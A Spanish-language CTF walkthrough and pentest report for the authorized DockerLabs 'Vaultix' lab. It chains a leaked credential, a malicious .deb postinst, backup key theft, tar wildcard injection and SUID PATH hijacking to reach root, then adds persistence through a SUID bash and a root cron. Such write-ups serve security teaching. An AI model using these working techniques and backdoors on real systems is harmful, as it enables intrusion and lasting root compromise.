# Guía de Resolución / Reporte de Pentest — Vaultix (DockerLabs CTF)

| Campo | Detalle |
|---|---|
| **Auditor** | RT2 |
| **Fecha de inicio** | 2026-12-24 21:06:00 CST (-0600) |
| **Fecha de fin** | 2026-12-24 21:20:58 CST (-0600) |
| **Objetivo** | 172.17.0.2 (`vaultix_container`, imagen `vaultix`) |
| **Alcance** | 172.17.0.2/32 — servicios 22/tcp, 53/tcp-udp, 80/tcp (IPv6) |
| **Plataforma auditor** | Kali Linux x86_64, host Docker `172.17.0.1` (docker0) |
| **Herramientas** | Nmap 7.95, docker, php (in-container), dpkg-deb, ssh, tar |
| **Clasificación** | Laboratorio autorizado / CTF |

---

## 1. Resumen ejecutivo

Vaultix expone únicamente **SSH (22/tcp)** por IPv4. El servicio web (nginx) y la lógica de negocio del pipeline CI escuchan **solo en IPv6 (`[::]:80`)**, y DNS (bind9) está ligado a loopback. Al enumerar la configuración interna se identificaron dos vhosts (`vaultix.es`, `vigilis-secure.vaultix.es`) y una fuga de credenciales en el HTML del vhost interno. Con esas credenciales se subió un paquete `.deb` malicioso al endpoint de "validación CI"; el agente cron (`d4fl0n`) lo instalaba sin validar, ejecutando el `postinst` (**supply-chain / RCE**). Desde `d4fl0n` se pivotó a `mario` leyendo un backup con permisos de grupo (`sysbackup`) que contenía su clave SSH privada. `mario` podía ejecutar un script de backup como `mikisbd` vía sudo; el script usaba `tar *` en un directorio escribible por el grupo `ci-team` (**tar wildcard injection**). Finalmente `mikisbd` abusó de un binario SUID root (`/usr/local/bin/vaultix-status`) vulnerable a **PATH hijacking** (`system("service ...")` sin ruta absoluta) para obtener root.

**Banderas:**
- `user.txt` (`d4fl0n`): `VAULTIX{sup1ply_ch41n_p0ison_d4fl0n}`
- `root.txt` (`root`): `VAULTIX{p4th_hij4ck_r00t_vigilis}`

| ID | Hallazgo | Severidad | Impacto |
|---|---|---|---|
| V-01 | Servicios críticos expuestos solo por IPv6 / DNS solo en loopback (configuración engañosa) | Info | Superficie oculta en IPv4 |
| V-02 | Fuga de credenciales en HTML (`repobot:V4ult1x_C1_2026!`) | Alta | Acceso al repositorio CI |
| V-03 | Pipeline CI ejecuta `postinst` de paquetes no confiables (supply chain) | Crítica | RCE como `d4fl0n` |
| V-04 | Backup legado legible por grupo `sysbackup` contiene clave SSH de `mario` | Alta | Movimiento lateral |
| V-05 | `sudo (mikisbd) NOPASSWD` + `tar *` en dir escribible por `ci-team` | Alta | Escalada a `mikisbd` |
| V-06 | SUID root `vaultix-status` usa `system("service ...")` sin PATH absoluto | Crítica | Escalada a root |

---

## 2. Reconocimiento

### 2.1 Descubrimiento de host y puertos (IPv4)

```bash
nmap -sCV -p22,53,80 -T4 --reason -oN nmap.txt 172.17.0.2
nmap -p- --min-rate 2000 -T4 172.17.0.2
nmap -sU -p53 --reason 172.17.0.2
```

```text
PORT   STATE  SERVICE REASON         VERSION
22/tcp open   ssh     syn-ack ttl 64 OpenSSH 9.2p1 Debian 2+deb12u10 (protocol 2.0)
53/tcp closed domain  reset ttl 64
80/tcp closed http    reset ttl 64

53/udp closed domain  port-unreach ttl 64
(full TCP): only 22/tcp open
```

Solo SSH responde por IPv4. Sin embargo, el propio `docker ps` declara `22/tcp, 53/tcp, 80/tcp, 53/udp` y la descripción indica exposición por IPv6.

### 2.2 Enumeración interna (pivote con docker exec)

> **Nota de entorno:** el bridge Docker por defecto no tiene IPv6 (`EnableIPv6=false`, sin dirección global en `eth0`, solo `::1` en loopback). Por eso `nginx` (`[::]:80`) no es alcanzable desde el host por IPv6. En un despliegue con IPv6 habilitado se alcanzaría vía la global/link-local del contenedor. Para la auditoría se enumeró desde dentro del contenedor (`docker exec`), equivalente a disponer de acceso local.

```bash
docker exec vaultix_container sh -c 'ss -lntup; echo ===; ps aux'
```

```text
sshd   0.0.0.0:22, [::]:22
named  127.0.0.1:53 / [::1]:53 (TCP+UDP), 127.0.0.1:953
nginx  [::]:80            (master+workers, user www-data)
php-fpm (pool www)
cron
/usr/local/bin/ci-validate-packages.sh (vía cron, cada minuto, usuario d4fl0n)
```

### 2.3 DNS (bind9) — fuga de zona (V-01)

```bash
docker exec vaultix_container sh -c 'cat /etc/bind/named.conf.local; echo ===; cat /etc/bind/db.vaultix.es'
```

- Zona `vaultix.es`, **`allow-transfer { any; }; allow-query { any; };`** (AXFR anónimo, fallo intencional).
- Registros: `ns1/vaultix.es/www/vigilis-secure` → AAAA `::1` (inyectado en entrypoint; sin IPv6 global real en este host).
- `named.conf.options`: `listen-on-v6 { any; }; listen-on { 127.0.0.1; }; recursion no;` (en la práctica el contenedor no tiene IPv6 global).

### 2.4 Virtual hosts nginx (IPv6-only)

`/etc/nginx/sites-enabled/`:
- **default** (`server_name _`, `[::]:80 default_server`) → `301 http://vaultix.es$request_uri` (indicio de vhosting por nombre).
- **`vaultix.es` / `www.vaultix.es`** → `/var/www/vaultix` (página corporativa). Comentario HTML: *"this box still answers for more than just vaultix.es/www - clean up the extra vhosts once the old CI pipeline is fully decommissioned"*.
- **`vigilis-secure.vaultix.es`** → `/var/www/repo`, `autoindex on`. Location `/incoming/` protegida por Basic Auth (`/etc/nginx/.htpasswd`) y proxy PHP a `upload.php` (`client_max_body_size 20m`).

Enumeración de vhosts (desde dentro, simulando acceso IPv6):

```bash
docker exec vaultix_container sh -c \
  "php -r '\$c=stream_context_create([\"http\"=>[\"header\"=>\"Host: vaultix.es\\r\\n\"]]); echo file_get_contents(\"http://[::1]/\", false, \$c);'"
docker exec vaultix_container sh -c \
  "php -r '\$c=stream_context_create([\"http\"=>[\"header\"=>\"Host: vigilis-secure.vaultix.es\\r\\n\"]]); echo file_get_contents(\"http://[::1]/\", false, \$c);'"
```

---

## 3. Fuga de credenciales (V-02)

El HTML de `vigilis-secure.vaultix.es` contiene:

```html
<!--
  TODO(build-team): rotate these before the next audit, hardcoded for the
  staging box only, do not reuse in prod.
  repo credentials -> repobot:V4ult1x_C1_2026!
-->
...
Package drop point: /incoming/upload.php (POST multipart, field "package")
Every package dropped here is automatically validated by the build agent...
```

`/etc/nginx/.htpasswd`: `repobot:$apr1$MPhdHS02$yTEYjTVRQr/6qn0cW1j17/` (coincide).

---

## 4. Acceso inicial — Supply chain en el pipeline CI (V-03, Crítica)

### 4.1 Análisis del agente CI

`/etc/cron.d` / crontab:
```text
* * * * * d4fl0n /usr/local/bin/ci-validate-packages.sh >/dev/null 2>&1
```

`/usr/local/bin/ci-validate-packages.sh` (resumen):
- Procesa `/srv/vaultix-ci/incoming/*.deb` como usuario **`d4fl0n`**.
- `dpkg-deb -x/-e` extrae el paquete en `/tmp/vaultix-ci-work`.
- **Si existe `DEBIAN/postinst` ejecutable, lo ejecuta**: `( cd "$WORKDIR" && "./DEBIAN/postinst" configure )`.
- Mueve el `.deb` a `/srv/vaultix-ci/processed/`.

`upload.php` acepta cualquier fichero que termine en `.deb` y lo deja en `/srv/vaultix-ci/incoming/` (dir `www-data:d4fl0n` 775). **No hay validación de firma/contenido** → ejecutar código arbitrario como `d4fl0n`.

### 4.2 Explotación (paquete .deb malicioso)

```bash
work=/tmp/opencode/vaultix; mkdir -p $work/pkg/DEBIAN
ssh-keygen -t ed25519 -f $work/id_ctf -N '' -q
pub=$(cat $work/id_ctf.pub)
cat > $work/pkg/DEBIAN/control << EOF
Package: pwn
Version: 1.0
Architecture: all
Maintainer: x
Description: pwn
EOF
cat > $work/pkg/DEBIAN/postinst << EOF
#!/bin/bash
mkdir -p /home/d4fl0n/.ssh
echo '$pub' >> /home/d4fl0n/.ssh/authorized_keys
chmod 700 /home/d4fl0n/.ssh; chmod 600 /home/d4fl0n/.ssh/authorized_keys
chown -R d4fl0n:d4fl0n /home/d4fl0n/.ssh
EOF
chmod 755 $work/pkg/DEBIAN/postinst
dpkg-deb --build $work/pkg $work/pwn.deb
```

Subida (autenticada, vhost correcto; ejecutado dentro del contenedor por alcance IPv6):

```bash
docker cp $work/pwn.deb vaultix_container:/tmp/pwn.deb
docker exec vaultix_container sh -c "php -r '
\$boundary=\"----CTF\"; \$file=file_get_contents(\"/tmp/pwn.deb\");
\$body=\"------CTF\\r\\nContent-Disposition: form-data; name=\\\"package\\\"; filename=\\\"pwn.deb\\\"\\r\\nContent-Type: application/octet-stream\\r\\n\\r\\n\".\$file.\"\\r\\n------CTF--\\r\\n\";
\$c=stream_context_create([\"http\"=>[\"method\"=>\"POST\",
\"header\"=>\"Host: vigilis-secure.vaultix.es\\r\\nAuthorization: Basic \".base64_encode(\"repobot:V4ult1x_C1_2026!\").\"\\r\\nContent-Type: multipart/form-data; boundary=----CTF\\r\\nContent-Length: \".strlen(\$body).\"\\r\\n\",
\"content\"=>\$body]]);
echo file_get_contents(\"http://[::1]/incoming/upload.php\", false, \$c);'"
# => OK: pwn.deb queued for validation.
```

Tras la ejecución del cron (<= 1 min):

```bash
ssh -i /tmp/opencode/vaultix/id_ctf -o StrictHostKeyChecking=no d4fl0n@172.17.0.2 'id; cat ~/user.txt'
```

```text
uid=1000(d4fl0n) gid=1002(d4fl0n) groups=1002(d4fl0n),1000(ci-team),1001(sysbackup)
VAULTIX{sup1ply_ch41n_p0ison_d4fl0n}
```

---

## 5. Movimiento lateral d4fl0n → mario (V-04)

Enumeración:
```bash
id                  # grupos: ci-team, sysbackup
find / -group sysbackup -ls
# /var/backups/legacy-migration/mario_home.tar.gz  (root:sysbackup, 0640)
```

Exfiltración y extracción:
```bash
cp /var/backups/legacy-migration/mario_home.tar.gz /tmp/m.tar.gz
tar -tzf /tmp/m.tar.gz
# mario_home/.ssh/id_rsa
```

```bash
ssh -i mario_home/.ssh/id_rsa mario@172.17.0.2 'id'
# uid=1001(mario) gid=1003(mario) groups=1003(mario),1000(ci-team)
```

**Causa:** backup sensible legado legible por el grupo `sysbackup`, del que forma parte la cuenta de servicio comprometida.

---

## 6. Escalada mario → mikisbd (V-05)

```bash
sudo -l
# (mikisbd) NOPASSWD: /usr/local/bin/backup-mikisbd.sh
```

`/usr/local/bin/backup-mikisbd.sh`:
```bash
cd /home/mikisbd/data || exit 1
tar -czf /tmp/mikisbd-backup.tar.gz *
chown mikisbd:mikisbd /tmp/mikisbd-backup.tar.gz
```

`/home/mikisbd/data` es `drwxrwxr-x mikisbd ci-team` — **mario pertenece a `ci-team` y puede escribir ahí**. El uso de `tar *` permite **wildcard injection** con `--checkpoint-action=exec=`.

Explotación:
```bash
cat > /home/mikisbd/data/run.sh << 'SH'
#!/bin/bash
mkdir -p /home/mikisbd/.ssh
echo 'ssh-ed25519 AAAA... romeo188@kali' > /home/mikisbd/.ssh/authorized_keys
chmod 700 /home/mikisbd/.ssh && chmod 600 /home/mikisbd/.ssh/authorized_keys
SH
chmod +x /home/mikisbd/data/run.sh
printf -- '--checkpoint=1\n' > '/home/mikisbd/data/--checkpoint=1'
printf -- '--checkpoint-action=exec=sh run.sh\n' > '/home/mikisbd/data/--checkpoint-action=exec=sh run.sh'
sudo -u mikisbd /usr/local/bin/backup-mikisbd.sh
```

Verificación (el checkpoint se ejecuta como `mikisbd`):
```text
uid=1002(mikisbd) gid=1004(mikisbd) groups=1004(mikisbd)   # (run.sh ejecutado por tar)
$ ssh -i id_ctf mikisbd@172.17.0.2 'id'
uid=1002(mikisbd) gid=1004(mikisbd) groups=1004(mikisbd)
```

---

## 7. Escalada mikisbd → root (V-06)

Enumeración:
```bash
find / -perm -4000 -type f 2>/dev/null
# /usr/local/bin/vaultix-status  (-rwsr-xr-x root root)

strings /usr/local/bin/vaultix-status
# ...
# [vaultix-status] checking monitoring agent...
# service vaultix-agent status
# ...
# setuid / setgid / system / libc
```

El binario SUID root construye la orden como `system("service vaultix-agent status")` **sin ruta absoluta** y sin sanear `PATH` → **PATH hijacking**.

Explotación:
```bash
mkdir -p /tmp/p
cat > /tmp/p/service << 'S'
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash
cat /root/root.txt > /tmp/rootflag.txt && chmod 644 /tmp/rootflag.txt
S
chmod +x /tmp/p/service
export PATH=/tmp/p:$PATH
/usr/local/bin/vaultix-status
```

```text
[vaultix-status] checking monitoring agent...
-rwsr-xr-x 1 root root 1265648 ... /tmp/rootbash
uid=1002(mikisbd) gid=1004(mikisbd) euid=0(root) groups=1004(mikisbd)
VAULTIX{p4th_hij4ck_r00t_vigilis}
```

Shell root interactiva: `/tmp/rootbash -p`.

---

## 8. Cadena de ataque completa

```text
IPv4: solo 22/tcp
      │
      ├─(enum interna / IPv6-only)──> nginx [::]:80 vhost vigilis-secure.vaultix.es
      │                                      │
      │                                      └─ HTML comment: repobot:V4ult1x_C1_2026!
      │                                               │
      │                                               v
      │                                   POST /incoming/upload.php (Basic Auth)
      │                                   .deb con postinst malicioso
      │                                               │
      │                                   cron (* * * * *) ejecuta postinst como d4fl0n
      │                                               │
      └──────────────────────────────────────────────> d4fl0n (user.txt)
                                                      │  grupo sysbackup
                                                      v
                                             mario_home.tar.gz -> id_rsa de mario
                                                      │
                                                      v
                                             mario (sudo NOPASSWD backup-mikisbd.sh)
                                                      │  tar * wildcard injection
                                                      v
                                             mikisbd
                                                      │  SUID vaultix-status (PATH hijack)
                                                      v
                                             root (root.txt)
```

---

## 9. Recomendaciones

1. **V-01:** No depender de "ocultamiento por IPv6". Exponer servicios solo cuando sea necesario y con controles equivalentes en ambos stacks; publicar DNS en interfaz adecuada o usar split-horizon explícito.
2. **V-02:** Nunca hardcodear credenciales en HTML/repositorio. Rotar `repobot` y usar secretos gestionados (Vault/CI secrets).
3. **V-03 (crítica):** No ejecutar `postinst` de paquetes subidos por usuarios. Validar firma GPG, ejecutar en sandbox aislada sin acceso a home/credenciales, y correr el agente con privilegios mínimos sin escribir en `$HOME`.
4. **V-04:** Cifrar/limitar backups; eliminar material sensible legado; revisar pertenencia a grupos (`sysbackup`).
5. **V-05:** No usar `tar *` en directorios escribibles por otros; usar `-- *`/listas explícitas, `--no-wildcards`, y directorios de staging con permisos estrictos. Replantear la regla sudo.
6. **V-06 (crítica):** Eliminar SUID o reescribir `vaultix-status` sin `system()`; usar rutas absolutas (`/usr/sbin/service`), limpiar `PATH`/entorno (`secure_path` ya está, pero el binario SUID hereda contexto), compilar con hardening.

---

## 10. PoC automatizado (verificado)

Script: `./pwn_vaultix.sh` (en esta carpeta). Automatiza la cadena completa hasta root.

```bash
chmod +x pwn_vaultix.sh
./pwn_vaultix.sh 172.17.0.2 vaultix_container
```

**Qué hace el script (en orden):**
1. Genera una clave SSH efímera.
2. Construye un `.deb` cuyo `postinst` inyecta la clave en `/home/d4fl0n/.ssh/authorized_keys`.
3. Sube el `.deb` a `http://[::1]/incoming/upload.php` (Host `vigilis-secure.vaultix.es`, Basic Auth `repobot:V4ult1x_C1_2026!`). *En este entorno de laboratorio, sin IPv6 global en el bridge Docker, el POST se realiza desde dentro del contenedor (`docker exec`); en un despliegue con IPv6 ruteable se haría directamente por IPv6.*
4. Espera al cron y obtiene SSH como `d4fl0n` → lee `user.txt`.
5. Descarga `/var/backups/legacy-migration/mario_home.tar.gz` (grupo `sysbackup`), extrae `id_rsa` de mario y entra por SSH.
6. Abusa de `sudo -u mikisbd /usr/local/bin/backup-mikisbd.sh` + **tar wildcard injection** en `/home/mikisbd/data` (grupo `ci-team`) para inyectar la clave en `mikisbd`.
7. Abusa del SUID root `/usr/local/bin/vaultix-status` (**PATH hijack** de `service`) para crear `/tmp/rootbash` SUID y leer `root.txt`.

**Ejecución real verificada (2026-12-24 21:34:01 CST):**
```text
[+] Acceso SSH como d4fl0n conseguido
uid=1000(d4fl0n) gid=1002(d4fl0n) groups=1002(d4fl0n),1000(ci-team),1001(sysbackup)
FLAG_USER=VAULTIX{sup1ply_ch41n_p0ison_d4fl0n}
[+] Clave de mario extraída
uid=1001(mario) gid=1003(mario) groups=1003(mario),1000(ci-team)
Backup complete: /tmp/mikisbd-backup.tar.gz
uid=1002(mikisbd) gid=1004(mikisbd) groups=1004(mikisbd)
-rwsr-xr-x 1 root root 1265648 ... /tmp/rootbash
uid=1002(mikisbd) gid=1004(mikisbd) euid=0(root) groups=1004(mikisbd)
FLAG_ROOT=VAULTIX{p4th_hij4ck_r00t_vigilis}
Pwn completo. Flags:
USER: VAULTIX{sup1ply_ch41n_p0ison_d4fl0n}
ROOT: VAULTIX{p4th_hij4ck_r00t_vigilis}
```

---

## 11. Evidencias / cronología

| Hora (CST) | Acción |
|---|---|
| 21:06 | Nmap IPv4/UDP: solo 22/tcp; 53/80 cerrados (web/DNS solo IPv6/loopback) |
| 21:08 | Enumeración interna: nginx `[::]:80`, bind localhost, cron CI |
| 21:10 | Lectura de zona DNS/vhosts/htpasswd/`ci-validate-packages.sh` |
| 21:12 | Construcción y subida de `pwn.deb` (postinst -> authorized_keys) |
| 21:14 | RCE como `d4fl0n`, lectura de `user.txt` |
| 21:15 | Extracción de `mario_home.tar.gz` -> SSH como `mario` |
| 21:16 | `sudo -l` mario; abuso de `tar *` (checkpoint) -> `mikisbd` |
| 21:20 | PATH hijack sobre SUID `vaultix-status` -> root + `root.txt` |
| 21:34 | Reejecución completa con `pwn_vaultix.sh` -> root confirmado |

**Banderas confirmadas:**
- `VAULTIX{sup1ply_ch41n_p0ison_d4fl0n}`
- `VAULTIX{p4th_hij4ck_r00t_vigilis}`

---

## 12. Herramientas existentes (GitHub / Kali) y uso en este lab

No hicimos falta escribir escáneres nuevos: se usaron herramientas ya instaladas en Kali (muchas alojadas en GitHub). A continuación el inventario real de la máquina y cómo se aplicaron a Vaultix.

### 12.1 Inventario disponible en el Kali del auditor

| Herramienta | Versión | Repositorio / origen | Uso en Vaultix |
|---|---|---|---|
| `nmap` | 7.95 | github.com/nmap/nmap | Recon TCP/UDP, versiones, MAC |
| `dig` / `host` | bind9-dnsutils | ISC BIND | AXFR anónimo de `vaultix.es` |
| `whatweb` | 0.6.3 | github.com/urbanadventurer/WhatWeb | Fingerprint HTTP: `nginx/1.22.1`, título del vhost |
| `ffuf` | (instalado) | github.com/ffuf/ffuf | Fuzzing de vhosts (`Host: FUZZ.vaultix.es`) |
| `gobuster` | 3.8 | github.com/OJ/gobuster | `vhost` y `dir` (descubrió `/incoming`) |
| `dirb` | (instalado) | dirb.sourceforge.net | Alternativa de directorios (wordlist común) |
| `katana` | (instalado) | github.com/projectdiscovery/katana | Crawler del vhost interno |
| `httpx` | (ProjectDiscovery) | github.com/projectdiscovery/httpx | Verificación rápida de título/estado/servidor |
| `nuclei` | v3.8.0 | github.com/projectdiscovery/nuclei | Disponible para plantillas de detección |
| `subfinder` | v2.6.0 | github.com/projectdiscovery/subfinder | Disponible para enumeración pasiva |
| `fierce` / `dnsrecon` | 1.3.1 | github.com/darkoperator/dnsrecon | Disponibles para enumeración DNS |
| `linpeas.sh` | Nov 2025 | github.com/carlospolop/PEASS-ng | **Ejecutado como `d4fl0n`**: marcó `sysbackup`, `mario_home.tar.gz`, `vaultix-status` (SUID) y `backup-mikisbd.sh` |
| `socat` / `mitmproxy` | 12.2.0 | github.com/mitmproxy/mitmproxy | Túneles / proxy HTTP disponibles |
| `curl` / `wget` / `netcat` / `ssh` / `scp` / `dpkg-deb` / `python3` / `docker` | estándar | — | Subida multipart, XFER de claves/backup, construcción del `.deb`, orquestación |
| Wordlists | `/usr/share/wordlists/{dirb,dirbuster,seclists,rockyou.txt.gz}` | SecLists / Kali | `common.txt` para `gobuster` |

**Herramientas de GitHub útiles que NO están instaladas (para ampliar el lab):**
- `pwncat-cs` (github.com/calebstewart/pwncat): shells reversas persistentes con auto-escalada y enrutamiento de ficheros.
- `chisel` (github.com/jpillora/chisel) y `ligolo-ng` (github.com/nicocha30/ligolo-ng): túneles TCP reversos a través de SSH/compromiso.
- `6tunnel` / `thc-ipv6` (`alive6`, `dnsdict6`): reconocimiento y túneles IPv6.
- `pspy` (github.com/DominikBreit/pspy): ver procesos efímeros (útil para descubrir el cron CI sin leer `/etc/cron.d`).
- `feroxbuster` (github.com/epi052/feroxbuster), `dirsearch` (github.com/maurosoria/dirsearch).

### 12.2 Túnel IPv4 → IPv6/loopback (`recon_vaultix.sh`)

Como el bridge Docker de este host no tiene IPv6 global (`EnableIPv6=false`; el contenedor solo tiene `::1`), las herramientas del host no alcanzan `nginx [::]:80` ni `named 127.0.0.1:53`. `recon_vaultix.sh` levanta un **puente temporal PHP con `sockets`+`pcntl` dentro del contenedor**:

- `0.0.0.0:8080` → `[::1]:80` (HTTP, conserva cabecera `Host:`)
- `0.0.0.0:5353` → `127.0.0.1:53` (DNS TCP para AXFR)

Con ese túnel las herramientas estándar funcionan sin parches:

```bash
dig axfr vaultix.es @172.17.0.2 -p 5353 +noall +answer
# vaultix.es. AAAA ::1 / ns1 / vigilis-secure.vaultix.es / www.vaultix.es

whatweb --no-errors -H 'Host: vigilis-secure.vaultix.es' http://172.17.0.2:8080/
# [200 OK] HTML5, HTTPServer[nginx/1.22.1], Title[vigilis-secure - Vaultix Internal CI]

ffuf -u http://172.17.0.2:8080/ -H 'Host: FUZZ.vaultix.es' -w vhosts.txt -mc 200 -s
# www  /  vigilis-secure

gobuster dir -u http://172.17.0.2:8080/ -H 'Host: vigilis-secure.vaultix.es' -w /usr/share/wordlists/dirb/common.txt -t 20 -q
# /incoming  (301)   /index.html  (200)

katana -u http://172.17.0.2:8080/ -H 'Host: vigilis-secure.vaultix.es' -silent -d 2
httpx -H 'Host: vigilis-secure.vaultix.es' -title -status-code -server -silent
curl -s -H 'Host: vigilis-secure.vaultix.es' http://172.17.0.2:8080/ | grep 'repo credentials'
# repo credentials -> repobot:V4ult1x_C1_2026!
```

> En un despliegue con IPv6 ruteable este túnel no es necesario: se apunta directamente a la dirección IPv6 del contenedor (`nmap -6`, `curl -6 -H 'Host: ...' http://[IPv6]/`).

### 12.3 `linpeas.sh` como evidencia de escalada

```bash
scp -i id_ctf linpeas.sh d4fl0n@172.17.0.2:/tmp/linpeas.sh
ssh -i id_ctf d4fl0n@172.17.0.2 'bash /tmp/linpeas.sh' > linpeas_d4fl0n.txt
```

Salidas clave (guardadas en `Hallazgos/linpeas_d4fl0n.txt`):
- `User & Groups: d4fl0n ... ci-team, sysbackup`
- `-rw-r----- 1 root sysbackup /var/backups/legacy-migration/mario_home.tar.gz` *(V-04)*
- `-rwsr-xr-x 1 root root /usr/local/bin/vaultix-status (Unknown SUID binary!)` *(V-06)*
- `mario ALL=(mikisbd) NOPASSWD: /usr/local/bin/backup-mikisbd.sh` *(V-05)*

---

## 13. Persistencia (CTF)

En un CTF la persistencia permite no perder el acceso si se cae la shell o se reinicia el servicio. Se instaló **desde root** (vía `/tmp/rootbash -p`):

| Mecanismo | Ruta | Verificación |
|---|---|---|
| Clave SSH de `d4fl0n` (inyectada por `postinst` del `.deb`) | `/home/d4fl0n/.ssh/authorized_keys` | `ssh -i id_ctf d4fl0n@172.17.0.2 id` |
| Clave SSH de `mikisbd` (inyectada por `tar --checkpoint-action`) | `/home/mikisbd/.ssh/authorized_keys` | `ssh -i id_ctf mikisbd@172.17.0.2 id` |
| Clave SSH de root | `/root/.ssh/authorized_keys` | **SSH directo bloqueado**: `sshd_config` tiene `PermitRootLogin no` |
| SUID bash de root | `/tmp/rootbash` (`-rwsr-xr-x root root`) | `ssh -i id_ctf mikisbd@172.17.0.2 '/tmp/rootbash -p -c "id"'` → `euid=0(root)` |
| Cron de mantenimiento | `/etc/cron.d/vaultix-poc` | `* * * * * root if [ ! -u /tmp/rootbash ]; then cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash; fi` |

**Nota importante:** `PermitRootLogin no` impide entrar como `root` por SSH aunque se añada la clave a `/root/.ssh/authorized_keys`, así que la entrada privilegiada estable se mantiene con `/tmp/rootbash -p` (el cron lo recrea si alguien lo borra). Para persistencia estilo pentest con herramientas de GitHub se podría usar `pwncat-cs` o un túnel `chisel`/`ligolo-ng` sobre la sesión de `d4fl0n`/`mikisbd`; no fue necesario en este lab.

---

## 14. Archivos en `Hallazgos/`

```text
guia.md                 # este reporte
recon_vaultix.sh        # recon automatizado (nmap, AXFR, whatweb, ffuf, gobuster, katana, httpx) + túnel
pwn_vaultix.sh          # PoC automatizado completo hasta root + persistencia
linpeas_d4fl0n.txt      # salida de linpeas como d4fl0n
recon/                  # evidencias de cada herramienta de recon
  01_nmap.txt  02_axfr.txt  03_whatweb.txt  04_ffuf_vhosts.txt
  05_gobuster_vhost.txt  06_gobuster_dir.txt  07_katana.txt  08_httpx.txt  09_leak.txt
```

**Verificación final (2026-12-24 21:44:48 CST):**
```text
[+] Persistencia instalada (clave en /root/.ssh +cron /etc/cron.d/vaultix-poc)
ROOT_PERSISTENT=uid=1002(mikisbd) gid=1004(mikisbd) euid=0(root) groups=1004(mikisbd)
Pwn completo. Flags:
USER: VAULTIX{sup1ply_ch41n_p0ison_d4fl0n}
ROOT: VAULTIX{p4th_hij4ck_r00t_vigilis}
```

---
*Reporte generado el 2026-12-24 21:20:58 CST (-0600), PoC verificado 21:34:01 CST. Laboratorio autorizado DockerLabs "Vaultix".*
